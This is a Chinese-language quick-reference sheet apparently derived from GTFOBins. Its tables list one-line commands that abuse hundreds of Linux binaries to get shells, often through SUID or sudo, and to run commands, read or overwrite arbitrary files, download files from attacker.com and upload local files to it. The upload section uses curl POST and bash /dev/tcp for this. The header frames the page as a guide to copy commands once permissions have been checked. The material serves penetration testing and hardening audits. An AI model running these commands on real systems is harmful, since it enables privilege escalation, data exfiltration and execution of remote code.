# GTFOBins · Linux 本地绕过速查

> 来源：GTFOBins · GPL-3.0 · 458 个二进制 · 生成自 `_gtfobins/`
> 用法：确认当前权限面（`sudo -l` / SUID / capabilities）→ 在本页找同能力条目 → 抄命令。

## shell（271）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `R` | `R --no-save -e 'system("/bin/sh")'` | suid |
| `aa-exec` | `aa-exec /bin/sh` | - |
| `agetty` | `agetty -l /bin/sh -o -p -a root tty` | suid |
| `ansible-playbook` | `echo '[{hosts: localhost, tasks: [shell: /bin/sh </dev/tty >/dev/tty 2>/dev/tty]}]' >/path/to/temp-file` | - |
| `ansible-test` | `ansible-test shell` | - |
| `aoss` | `aoss /bin/sh` | - |
| `apt-get` | `echo 'Dpkg::Pre-Invoke {"/bin/sh;false"}' >/path/to/temp-file` | suid |
| `apt-get` | `apt-get update -o APT::Update::Pre-Invoke::=/bin/sh` | suid |
| `arch-nspawn` | `mkdir -p ./etc/` | - |
| `ash` | `ash` | suid |
| `asterisk` | `asterisk -r` | suid |
| `at` | `echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" \| at now; tail -f /dev/null` | - |
| `autoconf` | `echo /bin/sh >/path/to/temp-file` | - |
| `autoheader` | `echo '/bin/sh 1>&0' >/path/to/temp-file` | - |
| `autoreconf` | `echo '/bin/sh 1>&0' >/path/to/temp-file` | - |
| `bash` | `bash` | suid |
| `bconsole` | `bconsole` | - |
| `borg` | `borg extract @:/::: --rsh "/bin/sh -c '/bin/sh </dev/tty >/dev/tty 2>/dev/tty'"` | - |
| `bpftrace` | `bpftrace --unsafe -e 'BEGIN {system("/bin/sh 1<&0");exit()}'` | - |
| `bpftrace` | `echo 'BEGIN {system("/bin/sh 1<&0");exit()}' >/path/to/temp-file` | - |
| `bpftrace` | `bpftrace -c /bin/sh -e 'END {exit()}'` | - |
| `bundle` | `BUNDLE_GEMFILE=x bundle exec /bin/sh` | - |
| `bundle` | `touch Gemfile` | - |
| `bundle` | `echo 'system("/bin/sh")' >Gemfile` | - |
| `busctl` | `busctl set-property org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager LogLevel s debug --address=unixexec:path=/bin/sh,argv1=-` | suid |
| `busctl` | `busctl --address=unixexec:path=/bin/sh,argv1=-c,argv2='/bin/sh -i 0<&2 1>&2'` | suid |
| `cabal` | `cabal exec --project-file=/dev/null -- /bin/sh` | suid |
| `capsh` | `capsh --` | suid |
| `cdist` | `cdist shell -s /bin/sh` | - |
| `certbot` | `certbot certonly -n -d x --standalone --dry-run --agree-tos --email x --logs-dir . --work-dir . --config-dir . --pre-hook '/bin/sh 1>&0 2>&0'` | - |
| `check_by_ssh` | `check_by_ssh -o "ProxyCommand /bin/sh -i <$(tty) \|& tee $(tty)" -H localhost -C x` | - |
| `check_ssl_cert` | `echo 'exec /bin/sh 0<&2 1>&2' >/path/to/temp-file` | - |
| `choom` | `choom -n 0 /bin/sh` | suid |
| `chroot` | `chroot /` | suid |
| `chrt` | `chrt 1 /bin/sh` | suid |
| `clisp` | `clisp -x '(ext:run-shell-command "/bin/sh")(ext:exit)'` | suid |
| `cmake` | `echo 'execute_process(COMMAND /bin/sh)' >/path/to/CMakeLists.txt` | - |
| `cobc` | `echo 'CALL "SYSTEM" USING "/bin/sh".' >/path/to/temp-file` | suid |
| `codex` | `codex sandbox linux /bin/sh` | - |
| `composer` | `echo '{"scripts":{"x":"/bin/sh"}}' >composer.json` | - |
| `cpio` | `echo '/bin/sh </dev/tty >/dev/tty' >localhost` | - |
| `cpulimit` | `cpulimit -l 100 -f -- /bin/sh` | suid |
| `csh` | `csh` | suid |
| `csvtool` | `csvtool call '/bin/sh;false' /etc/hosts` | suid |
| `ctr` | `ctr run --rm --mount type=bind,src=/,dst=/,options=rbind -t docker.io/library/alpine:latest x` | - |
| `dash` | `dash` | - |
| `dc` | `dc -e '!/bin/sh'` | suid |
| `debugfs` | `debugfs` | suid |
| `dhclient` | `dhclient -sf /bin/sh` | - |
| `distcc` | `distcc /bin/sh` | suid |
| `dmsetup` | `dmsetup create base <<EOF` | suid |
| `doas` | `doas -u root /bin/sh` | - |
| `docker` | `docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh` | - |
| `docker` | `docker run --rm -it --privileged -u root alpine` | - |
| `dotnet` | `dotnet fsi` | - |
| `dpkg` | `dpkg -i x_1.0_all.deb` | - |
| `dvips` | `dvips -R0 texput.dvi` | suid |
| `easyrsa` | `echo 'set_var X "$(/bin/sh 1>&0)"' >/path/to/temp-file` | suid |
| `ed` | `ed` | suid |
| `elvish` | `elvish` | - |
| `emacs` | `emacs -Q -nw --eval '(term "/bin/sh")'` | - |
| `enscript` | `enscript /dev/null -qo /dev/null -I '/bin/sh >&2'` | suid |
| `env` | `env /bin/sh` | suid |
| `ex` | `ex -c ':!/bin/sh'` | suid |
| `expect` | `expect -c 'spawn /bin/sh;interact'` | suid |
| `fastfetch` | `echo '{"modules":[{"type":"command","key":"x","text":"exec /bin/sh 1>&0 2>&0"}]}' >/path/to/temp-file.jsonc` | suid |
| `find` | `find . -exec /bin/sh \; -quit` | suid |
| `firejail` | `firejail /bin/sh` | - |
| `fish` | `fish` | - |
| `flock` | `flock -u / /bin/sh` | suid |
| `forge` | `echo '#!/bin/sh' >/path/to/temp-file` | - |
| `ftp` | `ftp` | suid |
| `fzf` | `fzf --bind 'enter:execute(/bin/sh)'` | suid |
| `gawk` | `gawk 'BEGIN {system("/bin/sh")}'` | suid |
| `gcc` | `gcc -wrapper /bin/sh,-s x` | - |
| `gdb` | `gdb -nx -ex '!/bin/sh' -ex quit` | capabilities,suid |
| `gem` | `gem open -e '/bin/sh -s' debug` | - |
| `genie` | `genie -c '/bin/sh'` | - |
| `ghc` | `ghc -e 'System.Process.callCommand "/bin/sh"'` | - |
| `ghci` | `ghci` | - |
| `ginsh` | `ginsh` | suid |
| `git` | `PAGER='/bin/sh -c "exec sh 0<&1"' git -p help` | - |
| `git` | `git init .` | - |
| `git` | `ln -s /bin/sh git-x` | suid |
| `gnuplot` | `gnuplot -e 'system("/bin/sh 1>&0")'` | suid |
| `go` | `echo -e 'package main\nimport "syscall"\nfunc main(){\n\tsyscall.Exec("/bin/sh", []string{"/bin/sh", "-i"}, []string{})\n}' >/path/to/temp-file.go` | - |
| `grc` | `grc --pty /bin/sh` | - |
| `gtester` | `echo 'exec /bin/sh 0<&1' >/path/to/temp-file` | suid |
| `guile` | `guile -c '(system "/bin/sh")'` | suid |
| `hg` | `hg --config alias.x='!/bin/sh' x` | suid |
| `hping3` | `hping3` | suid |
| `iftop` | `iftop` | suid |
| `ionice` | `ionice /bin/sh` | suid |
| `ip` | `ip netns add foo` | suid |
| `ip` | `ip netns add foo` | - |
| `ispell` | `ispell /etc/hosts` | suid |
| `java` | `java Shell` | - |
| `jjs` | `jjs` | - |
| `joe` | `joe` | suid |
| `jrunscript` | `jrunscript -e 'exec("/bin/sh -c $@\|sh _ echo sh </dev/tty >/dev/tty 2>/dev/tty")'` | suid |
| `jshell` | `jshell` | - |
| `jtag` | `jtag --interactive` | - |
| `julia` | `julia -e 'run(`/bin/sh`)'` | suid |
| `ksu` | `ksu -q -e /bin/sh` | - |
| `kubectl` | `cat >/path/to/temp-file <<EOF` | - |
| `latex` | `latex --shell-escape '\immediate\write18{/bin/sh}'` | suid |
| `latexmk` | `latexmk -pdf -pdflatex='/bin/sh #' /dev/null` | - |
| `ld.so` | `/path/to/ld.so /bin/sh` | suid |
| `less` | `less /etc/hosts` | suid |
| `less` | `LESSOPEN="/bin/sh -s 1>&0 2>&0 # %s" less /etc/hosts` | - |
| `less` | `VISUAL='/bin/sh -s --' less /etc/hosts` | - |
| `lftp` | `lftp -c '!/bin/sh'` | suid |
| `loginctl` | `loginctl user-status` | - |
| `logrotate` | `echo -e '/path/to/temp-file.config {\nmail x@x.x\n}' >/path/to/temp-file.config` | - |
| `logsave` | `logsave /dev/null /bin/sh -i` | suid |
| `ltrace` | `ltrace -b -L /bin/sh` | - |
| `lua` | `lua -e 'os.execute("/bin/sh")'` | suid |
| `lxd` | `lxc init ubuntu:16.04 x -c security.privileged=true` | - |
| `lxd` | `lxc image import ./alpine*.tar.gz --alias x` | - |
| `m4` | `echo 'esyscmd(/bin/sh 0<&2 1>&2)' \| m4` | suid |
| … | 另有 151 条，见上游 | |

## command（37）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `acr` | `echo -e 'x:\n\t/bin/sh 1>&0 2>&0' >/path/to/temp-file` | suid |
| `aria2c` | `echo /path/to/command >/path/to/temp-file` | suid |
| `aria2c` | `aria2c --allow-overwrite --gid=aaaaaaaaaaaaaaaa --on-download-complete=/bin/sh http://attacker.com/aaaaaaaaaaaaaaaa` | suid |
| `at` | `echo /path/to/command \| at now` | - |
| `crash` | `CRASHPAGER=/path/to/command crash -h` | - |
| `crontab` | `crontab -e` | - |
| `dnf` | `dnf install -y x-1.0-1.noarch.rpm --disablerepo=*` | - |
| `dnsmasq` | `dnsmasq --conf-script='/path/to/command 1>&2'` | suid |
| `fail2ban-client` | `fail2ban-client add x` | - |
| `fail2ban-client` | `cat >/path/to/temp-dir/fail2ban.conf <<EOF` | - |
| `fastfetch` | `echo '{"modules":[{"type":"command","key":"x","text":"exec /path/to/command"}]}' >/path/to/temp-file.jsonc` | suid |
| `fzf` | `fzf --listen=12345` | suid |
| `less` | `cp /path/to/command ~/.lessfilter` | - |
| `less` | `LESSOPEN='/path/to/command # %s' less /etc/hosts` | - |
| `m4` | `echo 'esyscmd(/path/to/command)' \| m4` | suid |
| `nohup` | `nohup /path/to/command` | - |
| `opencode` | `opencode` | suid |
| `openvt` | `openvt -- /path/to/command` | - |
| `php` | `php -r 'echo shell_exec("/path/to/command");'` | suid |
| `php` | `php -r '$r=array(); exec("/path/to/command", $r); print(join("\n",$r));'` | suid |
| `php` | `php -r '$p = array(array("pipe","r"),array("pipe","w"),array("pipe", "w"));$h = @proc_open("/path/to/command", $p, $pipes);if($h&&$pipes){while(!feof($pipes[1])` | suid |
| `pkg` | `pkg install -y --no-repo-update ./x-1.0.txz` | - |
| `procmail` | `echo -e ':0\n\| /path/to/command >/path/to/temp-file` | - |
| `restic` | `RESTIC_PASSWORD_COMMAND='/path/to/command' restic backup` | - |
| `restic` | `restic --password-command='/path/to/command' backup` | - |
| `rpm` | `rpm -ivh x-1.0-1.noarch.rpm` | - |
| `rsyslogd` | `cat >/path/to/temp-file <<EOF` | - |
| `rustup` | `mkdir /path/to/temp-dir/bin/` | - |
| `snap` | `snap install xxxx_1.0_all.snap --dangerous --devmode` | - |
| `sshfs` | `sshfs -o ssh_command=/path/to/command x: /path/to/dir/` | - |
| `sysctl` | `sysctl 'kernel.core_pattern=\|/path/to/command'` | - |
| `systemd-run` | `systemd-run /path/to/command` | - |
| `tcpdump` | `echo /path/to/command >/path/to/temp-file` | sudo |
| `tcpdump` | `tcpdump -ln -i lo -w 'command-argument' -W 1 -G 1 -z /path/to/command` | - |
| `virsh` | `cat >/path/to/temp-file.xml <<EOF` | - |
| `yum` | `yum localinstall -y x-1.0-1.noarch.rpm` | - |
| `zic` | `echo 'Rule Jordan 0 1 xxx Jan lastSun 2 1:00d -' >/path/to/temp-file` | - |

## file-read（214）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `7z` | `7z a -ttar -an -so /path/to/input-file \| 7z e -ttar -si -so` | - |
| `alpine` | `alpine -F /path/to/input-file` | - |
| `apache2` | `apache2 -f /path/to/input-file` | - |
| `apache2` | `apache2 -C 'Define APACHE_RUN_DIR /' -C 'Include /path/to/input-file'` | - |
| `apache2ctl` | `apache2ctl -c 'Include /path/to/input-file'` | - |
| `ar` | `ar r /path/to/output-file /path/to/input-file` | - |
| `aria2c` | `aria2c -i /path/to/input-file` | - |
| `arj` | `arj a /path/to/output-file /path/to/input-file` | - |
| `arp` | `arp -v -f /path/to/input-file` | - |
| `as` | `as @/path/to/input-file` | - |
| `ascii-xfr` | `ascii-xfr -ns /path/to/input-file` | - |
| `ascii85` | `ascii85 /path/to/input-file \| ascii85 --decode` | - |
| `aspell` | `aspell -c /path/to/input-file` | - |
| `aspell` | `aspell --conf /path/to/input-file` | - |
| `atobm` | `atobm /path/to/input-file` | - |
| `aws` | `aws ec2 describe-instances --filter file:///path/to/input-file` | - |
| `base32` | `base32 /path/to/input-file \| base32 --decode` | - |
| `base58` | `base58 /path/to/input-file \| base58 --decode` | - |
| `base64` | `base64 /path/to/input-file \| base64 --decode` | - |
| `basenc` | `basenc --base64 /path/to/input-file \| basenc -d --base64` | - |
| `basez` | `basez /path/to/input-file \| basez --decode` | - |
| `bash` | `bash -c 'echo "$(</path/to/input-file)"'` | suid |
| `bash` | `HISTTIMEFORMAT=$'\r\e[K'` | - |
| `bbot` | `bbot -d -cy /path/to/input-file` | - |
| `bc` | `bc -s /path/to/input-file` | - |
| `bconsole` | `bconsole -c /path/to/file-input` | - |
| `bridge` | `bridge -b /path/to/input-file` | - |
| `bzip2` | `bzip2 -c /path/to/input-file \| bzip2 -d` | - |
| `cat` | `cat /path/to/input-file` | - |
| `check_cups` | `check_cups --extra-opts=@/path/to/input-file` | - |
| `check_log` | `check_log -F /path/to/input-file -O /dev/stdout` | - |
| `check_memory` | `check_memory --extra-opts=@/path/to/input-file` | - |
| `check_raid` | `check_raid --extra-opts=@/path/to/input-file` | - |
| `check_statusfile` | `check_statusfile /path/to/input-file` | - |
| `clamscan` | `touch x.yara` | - |
| `cmake` | `cmake -E cat /path/to/input-file` | - |
| `cmp` | `cmp /path/to/input-file /dev/zero -b -l` | - |
| `column` | `column /path/to/input-file` | - |
| `comm` | `comm /path/to/input-file /dev/null` | - |
| `cp` | `cp /path/to/input-file /dev/stdout` | - |
| `cpio` | `echo /path/to/input-file \| cpio -o` | - |
| `cpio` | `echo /path/to/input-file \| cpio -dp .` | sudo,suid |
| `csplit` | `csplit /path/to/input-file 1` | - |
| `csvtool` | `csvtool trim t /path/to/input-file` | - |
| `cupsfilter` | `cupsfilter -i application/octet-stream -m application/octet-stream /path/to/input-file` | - |
| `curl` | `curl file:///path/to/input-file` | - |
| `cut` | `cut -d '' -f1 /path/to/input-file` | - |
| `date` | `date -f /path/to/input-file` | - |
| `dd` | `dd if=/path/to/input-file` | - |
| `dialog` | `dialog --textbox /path/to/input-file 0 0` | - |
| `diff` | `diff --line-format=%L /dev/null /path/to/input-file` | - |
| `diff` | `diff --recursive /path/to/empty-dir /path/to/input-dir/` | - |
| `dig` | `dig -f /path/to/input-file` | - |
| `dmesg` | `dmesg -rF /path/to/input-file` | - |
| `docker` | `docker cp /path/to/input-file $CONTAINER_ID:input-file` | - |
| `dos2unix` | `dos2unix -f -O /path/to/input-file` | - |
| `dosbox` | `dosbox -c 'mount c /' -c 'type c:\path\to\input'` | - |
| `dosbox` | `dosbox -c 'mount c /' -c 'copy c:\path\to\input c:\path\to\output' -c exit` | - |
| `dotnet` | `dotnet fsi` | - |
| `ed` | `ed /path/to/input-file` | - |
| `efax` | `efax -d /path/to/input-file` | - |
| `egrep` | `grep '' /path/to/input-file` | - |
| `elvish` | `elvish -c 'print (slurp </path/to/input-file)'` | - |
| `emacs` | `emacs /path/to/input-file` | - |
| `eqn` | `eqn /path/to/input-file` | - |
| `espeak` | `espeak -qXf /path/to/input-file` | - |
| `exiftool` | `exiftool -filename=/path/to/output-file /path/to/input-file` | - |
| `expand` | `expand /path/to/input-file` | - |
| `expect` | `expect /path/to/input-file` | - |
| `fastfetch` | `fastfetch --file /path/to/input-file` | - |
| `fgrep` | `grep '' /path/to/input-file` | - |
| `file` | `file -f /path/to/input-file` | - |
| `file` | `file -m /path/to/input-file` | - |
| `find` | `find /path/to/input-file -exec cat {} \;` | - |
| `fmt` | `fmt -pNON_EXISTING_PREFIX /path/to/input-file` | - |
| `fmt` | `fmt -999 /path/to/input-file` | - |
| `fold` | `fold -w999 /path/to/input-file` | - |
| `fping` | `fping -f /path/to/input-file` | - |
| `gawk` | `gawk '//' /path/to/input-file` | - |
| `gcc` | `gcc -x c -E /path/to/input-file` | - |
| `gcc` | `gcc @/path/to/input-file` | - |
| `gcore` | `gcore $PID` | - |
| `genisoimage` | `genisoimage -q -o - /path/to/input-file` | - |
| `genisoimage` | `genisoimage -sort /path/to/input-file` | - |
| `git` | `git diff /dev/null /path/to/input-file` | - |
| `go` | `echo -e 'package main\nimport (\n\t"fmt"\n\t"os"\n)\n\nfunc main(){\n\tb, _ := os.ReadFile("/path/to/input-file")\n\tfmt.Print(string(b))\n}' >/path/to/temp-fil` | - |
| `grep` | `grep '' /path/to/input-file` | - |
| `gzip` | `gzip -c /path/to/input-file \| gzip -d` | capabilities |
| `head` | `head -c-0 /path/to/input-file` | - |
| `hexdump` | `hd /path/to/input-file` | - |
| `highlight` | `highlight --no-doc --failsafe /path/to/input-file` | - |
| `iconv` | `iconv -f 8859_1 -t 8859_1 /path/to/input-file` | - |
| `ip` | `ip -force -batch /path/to/input-file` | - |
| `jjs` | `jjs` | - |
| `join` | `join -a 2 /dev/null /path/to/input-file` | - |
| `jq` | `jq -Rr . /path/to/input-file` | - |
| `jrunscript` | `jrunscript -e 'br = new BufferedReader(new java.io.FileReader("/path/to/input-file"));` | - |
| `jshell` | `jshell` | - |
| `julia` | `julia -e 'print(open(f->read(f, String), "/path/to/input-file"))'` | - |
| `ksshell` | `ksshell -i /path/to/input-file` | - |
| `last` | `last -a -f /path/to/input-file` | - |
| `latex` | `latex '\documentclass{article}\usepackage{verbatim}\begin{document}\verbatiminput{/path/to/input-file}\end{document}'` | - |
| `latexmk` | `echo '\documentclass{article}\usepackage{verbatim}\begin{document}\verbatiminput{/path/to/input-file}\end{document}' >/path/to/temp-file` | - |
| `less` | `less /path/to/input-file` | - |
| `less` | `less /etc/hosts` | - |
| `less` | `LESSOPEN='echo /path/to/input-file # %s' less /etc/hosts` | - |
| `links` | `links /path/to/input-file` | - |
| `logrotate` | `logrotate /path/to/input-file` | - |
| `look` | `look '' /path/to/input-file` | - |
| `ltrace` | `ltrace -F /path/to/input-file /dev/null` | - |
| `lua` | `lua -e 'local f=io.open("/path/to/input-file", "rb"); io.write(f:read("*a")); io.close(f);'` | - |
| `lwp-download` | `lwp-download file:///path/to/input-file /dev/stdout` | - |
| `lwp-request` | `lwp-request file:///path/to/input-file` | - |
| `m4` | `m4 /path/to/input-file` | - |
| `make` | `make -s --eval='$(file >/dev/stdout,$(file </path/to/input-file))' .` | - |
| `man` | `man /path/to/input-file` | - |
| `mawk` | `mawk '//' /path/to/input-file` | - |
| `more` | `more /path/to/input-file` | - |
| `mosquitto` | `mosquitto -c /path/to/input-file` | - |
| `msgattrib` | `msgattrib -P /path/to/input-file` | - |
| … | 另有 94 条，见上游 | |

## file-write（92）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `arj` | `echo DATA >output-file` | - |
| `ash` | `ash -c 'echo DATA >/path/to/output-file'` | suid |
| `bash` | `bash -c 'echo DATA >/path/to/output-file'` | suid |
| `bash` | `HISTIGNORE='history *'` | - |
| `check_log` | `check_log -F /path/to/input-file -O /path/to/output-file` | - |
| `cp` | `echo DATA \| cp /dev/stdin /path/to/output-file` | - |
| `cpio` | `echo DATA >/path/to/temp-file` | sudo,suid |
| `csh` | `csh -c 'echo DATA >/path/to/output-file'` | suid |
| `csplit` | `echo DATA >/path/to/temp-file` | - |
| `csvtool` | `echo DATA >/path/to/temp-file` | - |
| `curl` | `echo DATA >/path/to/temp-file` | - |
| `dash` | `dash -c 'echo DATA >/path/to/output-file'` | - |
| `dd` | `echo DATA \| dd of=/path/to/output-file` | - |
| `dmidecode` | `dmidecode --no-sysfs -d x.dmi --dump-bin /path/to/output-file` | - |
| `docker` | `echo DATA >/path/to/temp-file` | - |
| `dos2unix` | `dos2unix -f -n /path/to/input-file /path/to/output-file` | - |
| `dosbox` | `dosbox -c 'mount c /' -c "echo DATA >c:\path\to\output" -c exit` | - |
| `ed` | `ed /path/to/output-file` | - |
| `elvish` | `elvish -c 'print DATA >/path/to/output-file'` | - |
| `emacs` | `emacs /path/to/output-file` | - |
| `exiftool` | `exiftool -filename=/path/to/output-file /path/to/input-file` | - |
| `exiftool` | `exiftool "-description<=/path/to/input-file --filename /path/to/output-file` | - |
| `exiftool` | `exiftool "-description=DATA --filename /path/to/output-file` | - |
| `exiftool` | `exiftool -description -W /path/to/output-file --filename /path/to/input-file` | - |
| `find` | `find / -fprintf /path/to/output-file DATA -quit` | - |
| `gawk` | `gawk 'BEGIN { print "DATA" > "/path/to/output-file" }'` | - |
| `gcc` | `gcc -x c /dev/null -o /path/to/input-file` | - |
| `gdb` | `gdb -nx -ex 'dump value /path/to/output-file "DATA"' -ex quit` | - |
| `git` | `git apply --unsafe-paths --directory / x.patch` | - |
| `go` | `echo -e 'package main\nimport "os"\nfunc main(){\n\tf, _ := os.OpenFile("/path/to/output-file", os.O_RDWR\|os.O_CREATE, 0644)\n\tf.Write([]byte("DATA\\n"))\n\tf` | - |
| `gtester` | `gtester DATA -o /path/to/output-file` | - |
| `hashcat` | `echo -n DATA \| tee /path/to/wordlist \| md5sum \| awk '{print $1}' >/path/to/hash` | - |
| `iconv` | `echo DATA \| iconv -f 8859_1 -t 8859_1 -o /path/to/output-file` | - |
| `iptables-save` | `iptables -A INPUT -i lo -j ACCEPT -m comment --comment DATA` | - |
| `jjs` | `jjs` | - |
| `jrunscript` | `jrunscript -e 'var fw=new java.io.FileWriter("/path/to/output-file");` | - |
| `jshell` | `jshell` | - |
| `julia` | `julia -e 'open(f->write(f, "DATA"), /path/to/output-file, "w")'` | - |
| `latex` | `latex '\documentclass{article}\newwrite\tempfile\begin{document}\immediate\openout\tempfile=output-file.tex\immediate\write\tempfile{DATA}\immediate\closeout\te` | - |
| `less` | `echo DATA \| less` | - |
| `logrotate` | `logrotate -l /path/to/output-file DATA` | - |
| `ltrace` | `ltrace -s 999 -o /path/to/input-file ltrace -F DATA` | - |
| `lua` | `lua -e 'local f=io.open("/path/to/output-file", "wb"); f:write("DATA"); io.close(f);'` | - |
| `lwp-download` | `echo DATA >/path/to/temp-file` | - |
| `lwp-download` | `lwp-download file:///path/to/input-file /path/to/output-file` | - |
| `make` | `make -s --eval='$(file >/path/to/output-file,DATA)' .` | - |
| `mawk` | `mawk 'BEGIN { print "DATA" > "/path/to/output-file" }'` | - |
| `mv` | `echo DATA >/path/to/temp-file` | - |
| `mypy` | `mypy /path/to/input-file --junit-xml /path/to/output-file` | - |
| `nano` | `nano /path/to/output-file` | - |
| `nmap` | `nmap -oG=/path/to/output-file DATA` | - |
| `node` | `node -e 'require("fs").writeFileSync("/path/to/output-file", "DATA")'` | - |
| `octave` | `octave-cli --eval 'fid = fopen("/path/to/output-file", "w"); fputs(fid, "DATA"); fclose(fid);'` | - |
| `openssl` | `echo DATA \| openssl enc -out /path/to/output-file` | - |
| `openssl` | `openssl enc -in /path/to/input-file -out /path/to/output-file` | - |
| `pandoc` | `echo DATA \| pandoc -t plain -o /path/to/output-file` | - |
| `pdflatex` | `pdflatex '\documentclass{article}\newwrite\tempfile\begin{document}\immediate\openout\tempfile=output-file.tex\immediate\write\tempfile{DATA}\immediate\closeout` | - |
| `php` | `php -r 'file_put_contents("/path/to/output-file", "DATA");'` | - |
| `puppet` | `puppet apply -e 'file { "/path/to/output-file": content => "DATA" }'` | - |
| `pwsh` | `pwsh -c '"DATA" \| Out-File /path/to/output-file'` | - |
| `python` | `python -c 'open("/path/to/output-file","w+").write("DATA")'` | - |
| `redis` | `redis-cli -h 127.0.0.1` | - |
| `rlwrap` | `rlwrap -l /path/to/output-file echo DATA` | - |
| `ruby` | `ruby -e 'File.open("/path/to/output-file", "w+") { \|f\| f.write("DATA") }'` | - |
| `rustc` | `echo 'fn main() { println!("DATA"); }' >/path/to/temp-file` | - |
| `rustdoc` | `echo '//! DATA' >/path/to/temp-file` | - |
| `screen` | `screen -L -Logfile /path/to/output-file echo DATA` | - |
| `screen` | `screen -L /path/to/output-file echo DATA` | - |
| `script` | `script -q -c '# DATA' /path/to/output-file` | - |
| `sed` | `sed -n '1s/.*/DATA/w /path/to/output-file' /etc/hosts` | - |
| `shred` | `shred -u /path/to/output-file` | - |
| `shuf` | `shuf -e DATA -o /path/to/output-file` | - |
| `socat` | `socat -u 'exec:echo DATA' open:/path/to/output-file,creat` | - |
| `sort` | `echo DATA \| sort -m -o /path/to/output-file` | - |
| `split` | `split -b 999 --additional-suffix suffix /path/to/input-file prefix` | - |
| `sqlite3` | `sqlite3 /dev/null -cmd '.output /path/to/output-file' 'select "DATA";'` | - |
| `ssh-copy-id` | `ssh-copy-id -f -i /path/to/input-file.pub -t /path/to/output-file user@host` | - |
| `strace` | `strace -s 999 -o /path/to/output-file strace - DATA` | - |
| `tar` | `echo DATA >/path/to/temp-file` | - |
| `tcpdump` | `tcpdump -ln -i lo -w /path/to/output-file -c 1 -Z user` | - |
| `tcsh` | `tcsh -c 'echo DATA >/path/to/output-file'` | suid |
| `tee` | `echo DATA \| tee /path/to/output-file` | - |
| `tsc` | `tsc /path/to/input-file.ts --outFile /path/to/output-file` | - |
| `update-alternatives` | `echo DATA >/path/to/temp-file` | - |
| `varnishncsa` | `varnishncsa -g request -q 'ReqURL ~ "/xxxxxxxxxx"' -F '%{yyy}i' -w /path/to/output-file` | - |
| `vi` | `vi /path/to/output-file` | - |
| `virsh` | `echo DATA >/path/to/temp-file` | - |
| `virsh` | `virsh -c qemu:///system pool-create-as x dir --target /path/to/dir/` | - |
| `wget` | `wget -i /path/to/input-file -o /path/to/output-file` | - |
| `wireshark` | `wireshark -c 1 -i lo -k -f 'udp port 12345' &` | - |
| `xxd` | `echo DATA \| xxd \| xxd -r - /path/to/output-file` | - |
| `zsh` | `zsh -c 'echo DATA >/path/to/output-file'` | - |

## download（34）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `ab` | `ab -v2 http://attacker.com/path/to/input-file` | - |
| `aria2c` | `aria2c -o /path/to/ouput-file http://attacker.com/path/to/input-file` | - |
| `bash` | `bash -c '{ echo -ne "GET /path/to/input-file HTTP/1.0\r\nhost: attacker.com\r\n\r\n" 1>&3; cat 0<&3; } \` | suid |
| `bash` | `bash -c 'echo "$(</dev/tcp/attacker.com/12345) >/path/to/output-file'` | suid |
| `code` | `code tunnel --name xxxxxx` | - |
| `curl` | `curl http://attacker.com/path/to/input-file -o /path/to/output-file` | - |
| `finger` | `finger x@attacker.com` | - |
| `ftp` | `ftp -a attacker.com` | - |
| `jjs` | `jjs` | - |
| `jrunscript` | `jrunscript -e 'cp("http://attacker.com/path/to/input-file","/path/to/output-file")'` | - |
| `julia` | `julia -e 'download("http://attacker.com/path/to/input-file", "/path/to/output-file")'` | - |
| `lua` | `lua -e '` | - |
| `lwp-download` | `lwp-download http://attacker.com/path/to/input-file /path/to/output-file` | - |
| `nc` | `nc -l -p 12345 >/path/to/output-file` | - |
| `nc` | `nc attacker.com 12345 >/path/to/output-file` | - |
| `nginx` | `cat >/path/to/temp-file <<EOF` | - |
| `node` | `node -e 'require("http").get("http://attacker.com/path/to/input-file", res => res.pipe(require("fs").createWriteStream("/path/to/output-file")))'` | - |
| `openssl` | `openssl s_client -quiet -connect attacker.com:12345 >/path/to/output-file` | - |
| `perl` | `perl -MIO::Socket::INET -e '$s=new IO::Socket::INET(PeerAddr=>"attacker.com",PeerPort=>80,Proto=>"tcp") or die; print $s "GET /path/to/input-file HTTP/1.1\r\nHo` | - |
| `php` | `php -r '$c=file_get_contents("http://attacker.com/path/to/input-file"); file_put_contents("/path/to/output-file", $c);'` | - |
| `python` | `python -c 'import sys; from os import environ as e` | - |
| `ruby` | `ruby -e 'require "open-uri"; download = URI.open("http://attacker.com/path/to/input-file"); IO.copy_stream(download, "/path/to/output-file")'` | - |
| `scp` | `scp user@attacker.com:/path/to/input-file /path/to/output-file` | - |
| `sftp` | `sftp user@attacker.com` | - |
| `smbclient` | `smbclient '\\attacker.com\share' -c 'get /path/to/input-file /path/to/output-file'` | - |
| `socat` | `socat -u tcp-connect:attacker.com:12345 open:/path/to/output-file,creat` | - |
| `ssh` | `ssh user@attacker.com 'cat /path/to/input-file"` | - |
| `sshfs` | `sshfs user@attacker.com:/ /path/to/dir/` | - |
| `tar` | `tar xvf user@attacker.com:/path/to/input-file.tar --rsh-command=/bin/ssh` | - |
| `tftp` | `tftp attacker.com` | - |
| `wget` | `wget http://attacker.com/path/to/input-file -O /path/to/output-file` | - |
| `whois` | `whois -h attacker.com -p 12345 x` | - |
| `yum` | `yum install http://attacker.com/path/to/input-file.rpm` | - |
| `zsh` | `zsh -c 'zmodload zsh/net/tcp;ztcp attacker.com 12345;echo -n "$(<&$REPLY)" >/path/to/output-file'` | - |

## upload（40）

| 二进制 | 最小命令 | 上下文 |
|---|---|---|
| `ab` | `ab -p /path/to/input-file http://attacker.com/` | - |
| `bash` | `bash -c 'echo -e "POST / HTTP/0.9\n\n$(</path/to/input-file)" >/dev/tcp/attacker.com/12345'` | suid |
| `bash` | `bash -c 'echo -n "$(</path/to/input-file)" >/dev/tcp/attacker.com/12345'` | suid |
| `busybox` | `busybox httpd -f -p 12345 -h .` | - |
| `cancel` | `cancel -h attacker.com:12345 -u DATA` | - |
| `code` | `code tunnel --name xxxxxx` | - |
| `curl` | `curl -X POST --data-binary @/path/to/input-file http://attacker.com` | - |
| `curl` | `curl -X POST --data-binary DATA http://attacker.com` | - |
| `curl` | `curl gopher://attacker.com:12345/_DATA` | - |
| `finger` | `finger DATA@attacker.com` | - |
| `ftp` | `ftp -a attacker.com` | - |
| `hping3` | `hping3 attacker.com --icmp --data 999 --sign xxx --file /path/to/input-file` | - |
